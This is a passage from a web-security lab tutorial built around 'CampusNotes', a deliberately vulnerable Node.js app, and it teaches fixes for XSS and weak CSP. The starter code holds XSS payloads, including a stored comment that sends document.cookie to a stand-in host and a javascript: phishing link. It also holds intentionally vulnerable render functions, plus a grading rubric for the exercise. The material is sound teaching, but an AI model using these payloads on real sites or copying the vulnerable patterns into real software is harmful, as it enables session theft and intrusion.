  <li><strong>Build Strict CSP &amp; safe violation reporting (<code>createStrictCsp</code>, <code>evaluateCspAttempt</code>, <code>sanitizeCspReport</code>):</strong> generate a fresh 128-bit cryptographic nonce per request (<code>crypto.randomBytes(16).toString('base64')</code>), emit <code>default-src 'none'</code>, <code>script-src 'nonce-...' 'strict-dynamic'</code>, <code>style-src 'self' 'nonce-...'</code>, <code>connect-src 'self'</code>, <code>object-src 'none'</code>, <code>base-uri 'none'</code>, <code>form-action 'self'</code>, <code>frame-ancestors 'none'</code>, optional Trusted Types, and <code>Report-Only</code> support; drop browser-extension noise (<code>chrome-extension:</code>, <code>moz-extension:</code>) and strip query tokens/fragments from <code>document-uri</code> and <code>blocked-uri</code> before logging.</li>
  <li><strong>Export all 8 functions and pass the 10-point automated rubric:</strong> because <code>01-starter-lo-hong.mjs</code> is a standalone exploit script (it exports nothing), create <code>chay/sec-2-5-lab/my-fix.mjs</code> from the starter skeleton below and <code>export</code> these exact 8 functions imported by the grader:
    <code>renderSearchAndCommentsSafe</code>, <code>safeHref</code>, <code>safeJsonLd</code>, <code>renderAuthorCardAndJsonLdSafe</code>, <code>renderMarkdownNoteSafe</code>, <code>createStrictCsp</code>, <code>evaluateCspAttempt</code>, and <code>sanitizeCspReport</code>.
    Then update line 18 of <code>03-bo-test-cham-diem.mjs</code> to <code>} from './my-fix.mjs';</code>, run <code>node --test</code>, and achieve <strong>10/10 passing tests</strong> (0 failures).</li>
</ol>

<p><strong>Starter skeleton for <code>chay/sec-2-5-lab/my-fix.mjs</code></strong> (shows all 8 required signatures and the exact return shapes verified by <code>03-bo-test-cham-diem.mjs</code>):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-2-5-lab/my-fix.mjs — fill in each TODO and run 03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Returns: { searchBanner: string, commentList: string, domNoticeTextNode: { sink: 'textContent', text: string, renderedHtmlPreview: string } }</span>
export function renderSearchAndCommentsSafe(conn, { rawQuery = '', rawHash = '' } = {}) { throw new Error('TODO'); }
<span class="tok-comment">// Returns: normalized safe URL string (or '#' when blocked)</span>
export function safeHref(rawUrl) { throw new Error('TODO'); }
<span class="tok-comment">// Returns: JSON string with &lt;, &gt;, &amp;, U+2028, U+2029 escaped as &#92;uXXXX</span>
export function safeJsonLd(data) { throw new Error('TODO'); }
<span class="tok-comment">// Returns: { safeUrl: string, linkHtml: string, jsonLdTag: string }</span>
export function renderAuthorCardAndJsonLdSafe(author, extraProps = {}, seoData = {}) { throw new Error('TODO'); }
<span class="tok-comment">// Returns: allowlist-sanitised HTML string (rendered from Markdown first, no post-mutation)</span>
export function renderMarkdownNoteSafe(rawMarkdown) { throw new Error('TODO'); }
<span class="tok-comment">// Returns: { headerName: string, headerValue: string, nonce: string }</span>
export function createStrictCsp({ nonce, reportOnly = false, reportEndpoint = '/api/csp-report', trustedTypesPolicy = 'dompurify-policy' } = {}) { throw new Error('TODO'); }
<span class="tok-comment">// Returns: { allowed: boolean, reason: string }</span>
export function evaluateCspAttempt(cspHeader, attempt) { throw new Error('TODO'); }
<span class="tok-comment">// Returns: { documentUri, violatedDirective, blockedUri, scriptSample } or null for extension noise</span>
export function sanitizeCspReport(rawPayload) { throw new Error('TODO'); }</code></pre>

<h3>Starter code — run and watch all 4 vulnerabilities break CampusNotes</h3>
<p>Create <code>chay/sec-2-5-lab/01-starter-lo-hong.mjs</code> with the code below and run <code>node chay/sec-2-5-lab/01-starter-lo-hong.mjs</code>. Notice that this starter intentionally mimics a real Node/Next.js app: comments are inserted using a parameterized SQLite statement (so SQL injection is already closed), yet Stored XSS still fires cleanly when the database rows are rendered back into HTML.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-2-5-lab/01-starter-lo-hong.mjs</span>
<span class="tok-comment">// Run: node chay/sec-2-5-lab/01-starter-lo-hong.mjs</span>
<span class="tok-comment">// Lab 2 Starter App: "CampusNotes" — deliberately vulnerable mini-app (LOCAL ONLY).</span>
import { DatabaseSync } from 'node:sqlite';

<span class="tok-comment">// --- Setup isolated in-memory SQLite database (no disk clutter, auto-cleaned) ---</span>
const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE comments (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    author TEXT NOT NULL,
    body TEXT NOT NULL
  );
&#96;);

<span class="tok-comment">// Parameterized INSERT stops SQLi, NOT Stored XSS!</span>
const insertComment = db.prepare('INSERT INTO comments (author, body) VALUES (?, ?)');
insertComment.run('minh_se', 'Great summary of HTTP headers!');
insertComment.run(
  'attacker_01',
  'Check my notes &lt;img src=x onerror="fetch(&#92;'https://baways.example/steal?c=&#92;'+document.cookie)"&gt;'
);

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// BUG 1 (Lesson 2.1): Stored XSS + Reflected XSS + DOM-based XSS</span>
<span class="tok-comment">// =========================================================================</span>
function renderSearchAndCommentsUnsafe(conn, { rawQuery = '', rawHash = '' }) {
  const rows = conn.prepare('SELECT id, author, body FROM comments ORDER BY id').all();
  <span class="tok-comment">// Reflected XSS: query string interpolated directly into HTML</span>
  const searchBanner = &#96;&lt;div class="banner"&gt;Results for: &#36;{rawQuery}&lt;/div&gt;&#96;;
  <span class="tok-comment">// Stored XSS: database rows interpolated without HTML encoding</span>
  const commentList = rows
    .map((r) =&gt; &#96;&lt;li&gt;&lt;strong&gt;&#36;{r.author}:&lt;/strong&gt; &#36;{r.body}&lt;/li&gt;&#96;)
    .join('&#92;n');
  <span class="tok-comment">// DOM-based XSS (simulated browser sink): location.hash written to innerHTML</span>
  const hashText = rawHash.startsWith('#') ? rawHash.slice(1) : rawHash;
  const domNoticeInnerHtml = &#96;&lt;div id="notice"&gt;&#36;{decodeURIComponent(hashText)}&lt;/div&gt;&#96;;
  return { searchBanner, commentList, domNoticeInnerHtml };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// BUG 2 (Lesson 2.2): React / Next.js Escape Hatches</span>
<span class="tok-comment">// - Unvalidated href (javascript: / // / /&#92;)</span>
<span class="tok-comment">// - Unfiltered prop spreading ({...extraProps})</span>
<span class="tok-comment">// - Raw JSON.stringify inside &lt;script type="application/ld+json"&gt;</span>
<span class="tok-comment">// =========================================================================</span>
function renderAuthorCardUnsafe(author, extraProps = {}, seoData = {}) {
  <span class="tok-comment">// Simulates &lt;a href={author.website} {...extraProps}&gt;{author.name}&lt;/a&gt;</span>
  const mergedProps = { href: author.website, ...extraProps };
  const dangerousKeys = Object.keys(mergedProps).filter(
    (k) =&gt; k === 'dangerouslySetInnerHTML' || /^on/i.test(k)
  );
  const linkHtml = &#96;&lt;a href="&#36;{mergedProps.href}"&gt;&#36;{author.name}&lt;/a&gt;&#96;;
  <span class="tok-comment">// Simulates Next.js SSR JSON-LD without escaping '&lt;'</span>
  const jsonLdTag = &#96;&lt;script type="application/ld+json"&gt;&#36;{JSON.stringify(seoData)}&lt;/script&gt;&#96;;
  return { linkHtml, dangerousKeys, jsonLdTag };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// BUG 3 (Lesson 2.3): Broken Regex Filter + Markdown XSS + Post-Sanitise Mutation + DOM Clobbering</span>
<span class="tok-comment">// =========================================================================</span>
function renderMarkdownNoteUnsafe(rawMarkdown) {
  <span class="tok-comment">// Naive regex blocklist removes only exact &lt;script&gt;...&lt;/script&gt;</span>
  let html = rawMarkdown.replace(/&lt;script[&#92;s&#92;S]*?&lt;&#92;/script&gt;/gi, '');
  <span class="tok-comment">// Converts Markdown links without checking URL protocol</span>
  html = html.replace(/&#92;[([^&#92;]]+)&#92;]&#92;(([^)]+)&#92;)/g, '&lt;a href="$2"&gt;$1&lt;/a&gt;');
  <span class="tok-comment">// Converts **bold**</span>
  html = html.replace(/&#92;*&#92;*([^*]+)&#92;*&#92;*/g, '&lt;strong&gt;$1&lt;/strong&gt;');
  <span class="tok-comment">// Post-sanitise string replacement ("smart token") accidentally re-opens HTML tags</span>
  html = html.replace(/&#92;{&#92;{BADGE&#92;}&#92;}/g, '&lt;img src=x onerror=alert("POST_MUTATION")&gt;');
  return html;
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// BUG 4 (Lesson 2.4): Weak Host-Allowlist CSP with 'unsafe-inline'</span>
<span class="tok-comment">// =========================================================================</span>
function buildWeakCspHeader() {
  return "default-src *; script-src 'self' 'unsafe-inline' 'unsafe-eval' https://cdn.example; style-src 'self' 'unsafe-inline'";
}

function simulateWeakCspCheck(header, attempt) {
  <span class="tok-comment">// Simplified educational evaluator illustrating why weak directives fail</span>
  if (attempt.kind === 'inline-script' &amp;&amp; header.includes("'unsafe-inline'")) {
    return { allowed: true, reason: "ALLOWED: 'unsafe-inline' lets injected inline scripts run" };
  }
  if (attempt.kind === 'external-script' &amp;&amp; header.includes(attempt.origin)) {
    return { allowed: true, reason: &#96;ALLOWED: host allowlist trusts &#36;{attempt.origin} (JSONP bypass)&#96; };
  }
  if (attempt.kind === 'base-tag' &amp;&amp; !header.includes('base-uri')) {
    return { allowed: true, reason: 'ALLOWED: missing base-uri permits &lt;base href&gt; hijacking' };
  }
  if (attempt.kind === 'connect' &amp;&amp; header.includes('default-src *')) {
    return { allowed: true, reason: 'ALLOWED: default-src * lets stolen data exfiltrate anywhere' };
  }
  return { allowed: false, reason: 'BLOCKED' };
}

try {
  console.log('=== [1] THREE KINDS OF XSS (Stored + Reflected + DOM-based) ===');
  const xssOut = renderSearchAndCommentsUnsafe(db, {
    rawQuery: '"&gt;&lt;svg onload=alert("REFLECTED")&gt;',
    rawHash: '#%3Cimg%20src=x%20onerror=alert(%22DOM_XSS%22)%3E',
  });
  console.log('Reflected banner:', xssOut.searchBanner);
  console.log('Stored comments:&#92;n' + xssOut.commentList);
  console.log('DOM sink (innerHTML):', xssOut.domNoticeInnerHtml);

  console.log('&#92;n=== [2] REACT / NEXT.JS ESCAPE HATCHES ===');
  const cardOut = renderAuthorCardUnsafe(
    { name: 'An Nguyen', website: ' &#92;tJaVaScRiPt:alert("HREF_XSS")' },
    { onClick: 'stealSession()', dangerouslySetInnerHTML: { __html: '&lt;img src=x onerror=alert(1)&gt;' } },
    { title: 'Week 2 Notes', author: '&lt;/script&gt;&lt;img src=x onerror=alert("JSONLD_BREAKOUT")&gt;' }
  );
  console.log('Unsafe link HTML:', cardOut.linkHtml);
  console.log('Smuggled dangerous React props:', cardOut.dangerousKeys);
  console.log('Broken SSR JSON-LD tag:', cardOut.jsonLdTag);

  console.log('&#92;n=== [3] BROKEN MARKDOWN / REGEX SANITISER ===');
  const mdInput = [
    '**Summary** &lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("NESTED_BYPASS")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
    '&lt;details open ontoggle=alert("REGEX_BYPASS")&gt;Click&lt;/details&gt;',
    '[Download slides](javascript:document.location="https://evil.example/phish")',
    '&lt;a id="APP_CONFIG" href=&quot;https://evil.example/api&quot;&gt;clobber&lt;/a&gt;',
    'Status: {{BADGE}}',
  ].join('&#92;n');
  console.log(renderMarkdownNoteUnsafe(mdInput));

  console.log('&#92;n=== [4] WEAK CSP FAILS AS SECOND LINE OF DEFENCE ===');
  const weakCsp = buildWeakCspHeader();
  console.log('Weak CSP:', weakCsp);
  const probes = [
    { kind: 'inline-script', label: 'Injected &lt;script&gt;steal()&lt;/script&gt;' },
    { kind: 'external-script', origin: 'https://cdn.example', label: 'JSONP &lt;script src="https://cdn.example/jsonp?cb=alert"&gt;' },
    { kind: 'base-tag', label: 'Injected &lt;base href=&quot;https://evil.example/&quot;&gt;' },
    { kind: 'connect', origin: 'https://baways.example', label: 'fetch("https://baways.example/exfil")' },
  ];
  for (const p of probes) {
    const res = simulateWeakCspCheck(weakCsp, p);
    console.log(&#96;- &#36;{p.label} =&gt; &#36;{res.reason}&#96;);
  }
} finally {
  db.close();
}</code></pre>

<div class="out">=== [1] THREE KINDS OF XSS (Stored + Reflected + DOM-based) ===
Reflected banner: &lt;div class="banner"&gt;Results for: "&gt;&lt;svg onload=alert("REFLECTED")&gt;&lt;/div&gt;
Stored comments:
&lt;li&gt;&lt;strong&gt;minh_se:&lt;/strong&gt; Great summary of HTTP headers!&lt;/li&gt;
&lt;li&gt;&lt;strong&gt;attacker_01:&lt;/strong&gt; Check my notes &lt;img src=x onerror="fetch('https://baways.example/steal?c='+document.cookie)"&gt;&lt;/li&gt;
DOM sink (innerHTML): &lt;div id="notice"&gt;&lt;img src=x onerror=alert("DOM_XSS")&gt;&lt;/div&gt;

=== [2] REACT / NEXT.JS ESCAPE HATCHES ===
Unsafe link HTML: &lt;a href=" 	JaVaScRiPt:alert("HREF_XSS")"&gt;An Nguyen&lt;/a&gt;
Smuggled dangerous React props: [ 'onClick', 'dangerouslySetInnerHTML' ]
Broken SSR JSON-LD tag: &lt;script type="application/ld+json"&gt;{"title":"Week 2 Notes","author":"&lt;/script&gt;&lt;img src=x onerror=alert(&#92;"JSONLD_BREAKOUT&#92;")&gt;"}&lt;/script&gt;

=== [3] BROKEN MARKDOWN / REGEX SANITISER ===
&lt;strong&gt;Summary&lt;/strong&gt; &lt;script&gt;alert("NESTED_BYPASS")&lt;/script&gt;
&lt;details open ontoggle=alert("REGEX_BYPASS")&gt;Click&lt;/details&gt;
&lt;a href="javascript:document.location="https://evil.example/phish""&gt;Download slides&lt;/a&gt;
&lt;a id="APP_CONFIG" href=&quot;https://evil.example/api&quot;&gt;clobber&lt;/a&gt;
Status: &lt;img src=x onerror=alert("POST_MUTATION")&gt;

=== [4] WEAK CSP FAILS AS SECOND LINE OF DEFENCE ===
Weak CSP: default-src *; script-src 'self' 'unsafe-inline' 'unsafe-eval' https://cdn.example; style-src 'self' 'unsafe-inline'
- Injected &lt;script&gt;steal()&lt;/script&gt; =&gt; ALLOWED: 'unsafe-inline' lets injected inline scripts run
- JSONP &lt;script src="https://cdn.example/jsonp?cb=alert"&gt; =&gt; ALLOWED: host allowlist trusts https://cdn.example (JSONP bypass)
- Injected &lt;base href=&quot;https://evil.example/&quot;&gt; =&gt; ALLOWED: missing base-uri permits &lt;base href&gt; hijacking
- fetch("https://baways.example/exfil") =&gt; ALLOWED: default-src * lets stolen data exfiltrate anywhere</div>

<p>Look closely at section <code>[3]</code> above: when the single-pass regex stripped the inner <code>&lt;script&gt;&lt;/script&gt;</code> out of <code>&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;</code>, the remaining pieces glued themselves back together into a live <code>&lt;script&gt;alert("NESTED_BYPASS")&lt;/script&gt;</code>! Meanwhile, <code>&lt;details open ontoggle=...&gt;</code> walked right past the filter because it never used the word <code>script</code> at all, and the weak CSP in section <code>[4]</code> waved every single exploit straight through.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Double-encoding on database write or adding one more regex blocklist.</strong> A very common panic fix during a sprint is either encoding HTML entities <em>before</em> inserting into SQLite/PostgreSQL (which corrupts raw data into <code>&amp;amp;quot;</code> in mobile apps, JSON APIs, and search) or stacking extra regexes like <code>replace(/onerror|onload|javascript:/gi, '')</code>. Both fail: HTML encoding belongs at the HTML render boundary, Markdown/HTML sanitisation must parse into an allowlist (<code>DOMPurify</code> / <code>sanitize-html</code> in production) with zero post-sanitise string edits, and URL validation must normalize C0 controls/tabs/newlines before checking an explicit protocol allowlist.</p></div>

<p><strong>Context-aware encoding cheat sheet:</strong> <code>escapeHtml()</code> is only safe for HTML text and <em>quoted</em> HTML attributes — it does <strong>not</strong> protect inline JavaScript or URL schemes. Match the encoder to the exact sink (see the <a href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">OWASP XSS Prevention Cheat Sheet</a> for full rules):</p>
<table>
  <thead>
    <tr><th>Output context</th><th>Example sink</th><th>Correct defence</th><th>Why <code>escapeHtml</code> alone fails</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>HTML text</strong></td><td><code>&lt;p&gt;DATA&lt;/p&gt;</code></td><td>Escape <code>&amp; &lt; &gt; " '</code> (or use <code>el.textContent</code> / JSX <code>{data}</code>)</td><td>Works here — browser decodes entities into literal text</td></tr>
    <tr><td><strong>Quoted HTML attribute</strong></td><td><code>&lt;input value="DATA"&gt;</code></td><td>Always wrap in quotes (<code>"..."</code> or <code>'...'</code>) + HTML-escape</td><td>Unquoted attributes (<code>value=DATA</code>) break out on spaces (<code>x onfocus=alert(1)</code>)</td></tr>
    <tr><td><strong>JavaScript string / <code>&lt;script&gt;</code></strong></td><td><code>&lt;script&gt;const s = "DATA"&lt;/script&gt;</code> or JSON-LD</td><td>Pass via <code>data-*</code> attribute + <code>JSON.parse</code>, or <code>JSON.stringify</code> + escape <code>&lt; &gt; &amp; U+2028/2029</code> (<code>&#92;u003c</code>)</td><td>HTML entities like <code>&amp;quot;</code> are not decoded inside <code>&lt;script&gt;</code> and do not stop quote or <code>&lt;/script&gt;</code> breakout</td></tr>
    <tr><td><strong>URL (<code>href</code> / query)</strong></td><td><code>&lt;a href="URL"&gt;</code> or <code>?q=DATA</code></td><td>Protocol allowlist (<code>safeHref</code>: <code>https:</code>, <code>http:</code>, <code>mailto:</code>, single-<code>/</code> path) + <code>encodeURIComponent()</code> for query params</td><td><code>javascript:alert(1)</code> contains none of <code>&amp; &lt; &gt; " '</code>, so <code>escapeHtml</code> lets it run untouched</td></tr>
  </tbody>
</table>

<h3>3-tier hints — read one tier at a time</h3>
<p>Attempt your own fix in <code>chay/sec-2-5-lab/my-fix.mjs</code> first. Only read Tier 1 if you get stuck, then Tier 2, and finally Tier 3 before opening the reference solution.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Hint Tier 1 · Direction</span><span class="lz-t">Separate every boundary by its exact context</span><span class="lz-d">Plain text in HTML needs 5-character HTML escaping; DOM text needs <code>textContent</code> (never <code>innerHTML</code>); URLs need a protocol allowlist; React props need a key allowlist; JSON-LD needs <code>&lt;</code> escaped to <code>&#92;u003c</code>; Markdown must be rendered <em>before</em> sanitising; and CSP needs a fresh cryptographic nonce + <code>'strict-dynamic'</code> instead of host allowlists.</span></div>
  <div class="lz-step"><span class="lz-k">Hint Tier 2 · Key details</span><span class="lz-t">Watch the sneaky edge cases in each helper</span><span class="lz-d">In <code>safeHref</code>, trim <code>[&#92;u0000-&#92;u0020]</code> at both ends and strip <code>[&#92;u0009&#92;u000A&#92;u000D]</code> everywhere before calling <code>new URL()</code>, and check relative paths with <code>/^&#92;/(?![/&#92;&#92;])/</code> so both <code>//evil.example</code> and <code>/&#92;evil.example</code> are rejected. In <code>renderMarkdownNoteSafe</code>, drop <code>id</code> and <code>name</code> attributes on every tag to prevent DOM Clobbering and never run <code>.replace()</code> after sanitisation.</span></div>
  <div class="lz-step"><span class="lz-k">Hint Tier 3 · Exact primitives</span><span class="lz-t">Exact Node.js &amp; CSP building blocks</span><span class="lz-d">Use <code>crypto.randomBytes(16).toString('base64')</code> for 128-bit CSP nonces; emit <code>script-src 'nonce-...' 'strict-dynamic'</code>, <code>object-src 'none'</code>, <code>base-uri 'none'</code>, <code>frame-ancestors 'none'</code>, and <code>connect-src 'self'</code>; switch header name to <code>Content-Security-Policy-Report-Only</code> when <code>reportOnly: true</code> (note: <code>report-uri</code> still works across browsers but is deprecated in CSP3 — in production also emit <code>report-to</code> + the <code>Reporting-Endpoints</code> header); and in <code>sanitizeCspReport</code>, return <code>null</code> for <code>chrome-extension:</code>/<code>moz-extension:</code> and strip <code>?query#hash</code> using <code>new URL(u)</code> (<code>origin + pathname</code>).</span></div>
</div>

<h3>Grading rubric (10 points total)</h3>
<p>Each rubric row maps 1-to-1 to a test in <code>03-bo-test-cham-diem.mjs</code>. Passing all 10 tests awards the full 10.0 points.</p>
<table>
  <thead>
    <tr><th>#</th><th>Criterion (maps to Lesson)</th><th>Test verification</th><th>Points</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td>Stored &amp; Reflected XSS encoded at render time; raw SQLite text intact (2.1)</td><td>Test #1: neutralizes <code>&lt;svg&gt;</code>/<code>&lt;img&gt;</code>; DB row stays unencoded</td><td>1.0</td></tr>
    <tr><td>2</td><td>Simulated DOM text sink neutralizes <code>location.hash</code> HTML (2.1)</td><td>Test #2: verifies <code>sink === 'textContent'</code> and exact escaped <code>renderedHtmlPreview</code> (no live tags; real browsers must use <code>el.textContent = decodeURIComponent(location.hash.slice(1))</code>)</td><td>1.0</td></tr>
    <tr><td>3</td><td>URL protocol allowlist blocks obfuscated <code>javascript:</code>, <code>data:</code>, <code>//</code>, <code>/&#92;</code> (2.2)</td><td>Test #3: blocks 5 hostile URLs; allows <code>https:</code>, <code>mailto:</code>, <code>/notes/42</code></td><td>1.0</td></tr>
    <tr><td>4</td><td>Prop allowlist blocks <code>onClick</code> / <code>dangerouslySetInnerHTML</code> + safe external link (2.2)</td><td>Test #4: drops dangerous props; adds <code>rel="noopener noreferrer"</code></td><td>1.0</td></tr>
    <tr><td>5</td><td>SSR JSON-LD blocks <code>&lt;/script&gt;</code> breakout while staying valid JSON (2.2)</td><td>Test #5: escapes <code>&lt;</code>, <code>&gt;</code>, <code>&amp;</code>, <code>U+2028/2029</code>; <code>JSON.parse</code> round-trips</td><td>1.0</td></tr>
    <tr><td>6</td><td>Markdown → allowlist sanitise blocks scripts/events/<code>javascript:</code> links (2.3)</td><td>Test #6: keeps <code>&lt;strong&gt;</code>/<code>&lt;em&gt;</code>/<code>&lt;code&gt;</code>/safe <code>&lt;a&gt;</code>; blocks attacks</td><td>1.0</td></tr>
    <tr><td>7</td><td>DOM Clobbering blocked (<code>id</code>/<code>name</code> stripped) &amp; zero post-sanitise mutation (2.3)</td><td>Test #7: strips <code>id="APP_CONFIG"</code>; leaves <code>{{BADGE}}</code> untouched</td><td>1.0</td></tr>
    <tr><td>8</td><td>Strict CSP generates unique 128-bit nonces and core directives (2.4)</td><td>Test #8: 16-byte nonce uniqueness + <code>'strict-dynamic'</code> + no <code>'unsafe-*'</code></td><td>1.0</td></tr>
    <tr><td>9</td><td>Strict CSP enforces nonce, blocks JSONP host bypass, <code>&lt;base&gt;</code>, <code>&lt;object&gt;</code>, exfil (2.4)</td><td>Test #9: allows valid nonce &amp; same-origin fetch; blocks 5 attack vectors</td><td>1.0</td></tr>
    <tr><td>10</td><td>Report-Only mode + CSP report sanitiser drops noise &amp; strips URL tokens (2.4)</td><td>Test #10: emits Report-Only header; drops <code>chrome-extension:</code>; strips <code>?token=</code></td><td>1.0</td></tr>
  </tbody>
</table>

<h3>In Spring Boot / Java: the four matching patches in one sprint</h3>
<p>Since you also learn Spring Boot (<a href="/courses/spring-boot">Spring Boot course</a>), notice that the exact same four Chapter 2 boundaries exist in Java web apps — only the API names change. A quick refresher on the Java syntax below: <code>@Service</code> registers a singleton helper bean in Spring's container, <code>OncePerRequestFilter</code> runs exactly once per HTTP request to attach a fresh cryptographic nonce, and <code>PolicyFactory</code> is the immutable allowlist object from <strong>OWASP Java HTML Sanitizer</strong>. <em>(This illustrative Java snippet is not executed in this Node.js lab; it covers the matching four defence boundaries — see the Java-specific notes below for minor library differences.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot 3+ / Spring Security 6+ equivalent (not executed in this lab)</span>
<span class="tok-comment">// 1. Lesson 2.1 (Thymeleaf): ALWAYS use th:text, NEVER th:utext for untrusted comments/queries</span>
<span class="tok-comment">//    &lt;div class="banner" th:text="'Results for: ' + &#36;{rawQuery}"&gt;&lt;/div&gt;</span>

<span class="tok-comment">// 2. Lesson 2.2 (Safe URL allowlist blocking javascript:, data:, // and /&#92;)</span>
public String safeHref(String rawUrl) {
    if (rawUrl == null) return "#";
    String cleaned = rawUrl
        .replaceAll("^[&#92;&#92;u0000-&#92;&#92;u0020]+|[&#92;&#92;u0000-&#92;&#92;u0020]+$", "")
        .replaceAll("[&#92;&#92;u0009&#92;&#92;u000A&#92;&#92;u000D]", "");
    if (cleaned.startsWith("/") &amp;&amp; !cleaned.startsWith("//") &amp;&amp; !cleaned.startsWith("/&#92;&#92;")) {
        return cleaned;
    }
    try {
        URI uri = URI.create(cleaned);
        String scheme = uri.getScheme();
        if ("https".equalsIgnoreCase(scheme) || "http".equalsIgnoreCase(scheme) || "mailto".equalsIgnoreCase(scheme)) {
            return uri.toASCIIString();
        }
    } catch (IllegalArgumentException ignored) {}
    return "#";
}

<span class="tok-comment">// 3. Lesson 2.3 (CommonMark -&gt; OWASP Java HTML Sanitizer allowlist, no post-mutation)</span>
@Service
public class SafeNoteMarkdownService {
    private final Parser mdParser = Parser.builder().build();
    private final HtmlRenderer mdRenderer = HtmlRenderer.builder()
        .escapeHtml(true).sanitizeUrls(true).build();
    private final PolicyFactory policy = new HtmlPolicyBuilder()
        .allowElements("p", "strong", "em", "code", "ul", "li", "a", "br")
        .allowUrlProtocols("https", "http", "mailto")
        .allowAttributes("href").onElements("a")
        .requireRelNofollowOnLinks() <span class="tok-comment">// adds rel="nofollow" only; add a custom AttributePolicy for noopener noreferrer ugc</span>
        .toFactory();

    public String renderSafe(String rawMarkdown) {
        String html = mdRenderer.render(mdParser.parse(rawMarkdown == null ? "" : rawMarkdown));
        return policy.sanitize(html);
    }
}

<span class="tok-comment">// 4. Lesson 2.4 (Per-request 128-bit nonce filter + Strict CSP / Report-Only)</span>
@Component
public class StrictCspNonceFilter extends OncePerRequestFilter {
    private final SecureRandom secureRandom = new SecureRandom();

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {
        byte[] bytes = new byte[16];
        secureRandom.nextBytes(bytes);
        String nonce = Base64.getEncoder().encodeToString(bytes);
        req.setAttribute("cspNonce", nonce);
        String policy = "default-src 'none'; script-src 'nonce-" + nonce + "' 'strict-dynamic'; "
            + "style-src 'self' 'nonce-" + nonce + "'; connect-src 'self'; "
            + "object-src 'none'; base-uri 'none'; frame-ancestors 'none'; report-uri /api/csp-report";
        <span class="tok-comment">// In production also emit report-to + Reporting-Endpoints header, and switch to Enforce after soak</span>
        res.setHeader("Content-Security-Policy-Report-Only", policy);
        chain.doFilter(req, res);
    }
}</code></pre>
<ul>
  <li><strong>Note on snippet 2 (<code>java.net.URI</code> vs. WHATWG <code>URL</code>):</strong> <code>java.net.URI</code> parses according to <strong>RFC 3986</strong> rather than the browser's WHATWG URL standard. Because a backslash <code>&#92;</code> is illegal in RFC 3986, payloads like <code>/&#92;evil.example</code> cause <code>URI.create(cleaned)</code> to throw <code>IllegalArgumentException</code> — catching it and returning <code>"#"</code> is the expected safe fallback (backing up the explicit <code>!cleaned.startsWith("/&#92;&#92;")</code> check). Note also that <code>toASCIIString()</code> does not strip <code>userinfo</code> (such as <code>user@host</code>), so add <code>uri.getRawUserInfo() == null</code> if your app forbids embedded credentials in URLs.</li>
  <li><strong>Note on snippet 3 (<code>HtmlPolicyBuilder</code> defaults &amp; <code>rel</code>):</strong> <code>HtmlPolicyBuilder</code> starts from an empty allowlist, so <code>id</code> and <code>name</code> are already disallowed by default (blocking DOM Clobbering automatically). However, <code>requireRelNofollowOnLinks()</code> only adds <code>rel="nofollow"</code> — unlike the Node.js lab helper which emits <code>rel="noopener noreferrer ugc nofollow"</code>; if you want the full <code>rel</code> set (especially if you allow <code>target="_blank"</code>), attach a custom <code>AttributePolicy</code> in Java.</li>
</ul>

<h3>Real-world perspective: why these exact 4 bugs matter at work &amp; in interviews</h3>
<p>Every bug you just reproduced in CampusNotes corresponds to a documented production incident or real engineering failure pattern across Chapter 2:</p>
<ul>
  <li><strong>Stored XSS &amp; broken blocklists (Bug 1 &amp; Bug 3):</strong> the classic <strong>Samy Worm on MySpace (October 2005)</strong> bypassed MySpace's tag denylist to spread across more than one million profiles in roughly twenty hours. Even mature libraries face edge cases — <strong>CVE-2020-26870</strong> (DOMPurify versions below <code>2.0.17</code>, disclosed late September / October 2020 and fixed in DOMPurify <code>2.0.17</code>, discovered by Michał Bentkowski at Securitum) showed how HTML/MathML namespace confusion can trigger <strong>Mutation XSS (mXSS)</strong>, proving why you must both keep sanitisers updated and never mutate HTML strings after sanitising.</li>
  <li><strong>React &amp; Next.js framework escape hatches (Bug 2):</strong> frameworks protect plain JSX text, not every boundary. <strong>CVE-2018-6341</strong> (patched in <code>react-dom</code> <code>16.0.1</code>, <code>16.1.2</code>, <code>16.2.1</code>, <code>16.3.3</code>, and <code>16.4.2</code> in August 2018) allowed XSS during SSR when attacker-controlled attribute names slipped through spread props. More recently, <strong>CVE-2026-44580 / GHSA-gx5p-jg67-6x7h</strong> (disclosed May 2026, affecting Next.js <code>&gt;= 13.0.0, &lt; 15.5.16</code> and <code>&gt;= 16.0.0, &lt; 16.2.5</code>, patched in <code>15.5.16</code> and <code>16.2.5</code>) demonstrated an SSR script-context breakout in <code>next/script</code> (<code>beforeInteractive</code>) — a direct cousin of unescaped JSON-LD tags.</li>
  <li><strong>Weak CSP &amp; exfiltration (Bug 4):</strong> Google researchers' ACM CCS 2016 study (<em>"CSP Is Dead, Long Live CSP!"</em>) proved that the vast majority of host-allowlist CSPs in the wild were bypassable through JSONP endpoints and script gadgets, driving the industry toward nonce-based Strict CSP with <code>'strict-dynamic'</code>. Meanwhile, in the <strong>British Airways / Magecart incident (August–September 2018)</strong>, a 22-line skimmer injected into a payment-page script sent card details to a lookalike domain (<code>baways.com</code>); while CSP alone does not stop an already-trusted script that gets tampered with (which calls for Subresource Integrity or self-hosted verified scripts), a tight <code>connect-src</code> and <code>form-action</code> dramatically narrows exfiltration channels and fires violation alerts immediately.</li>
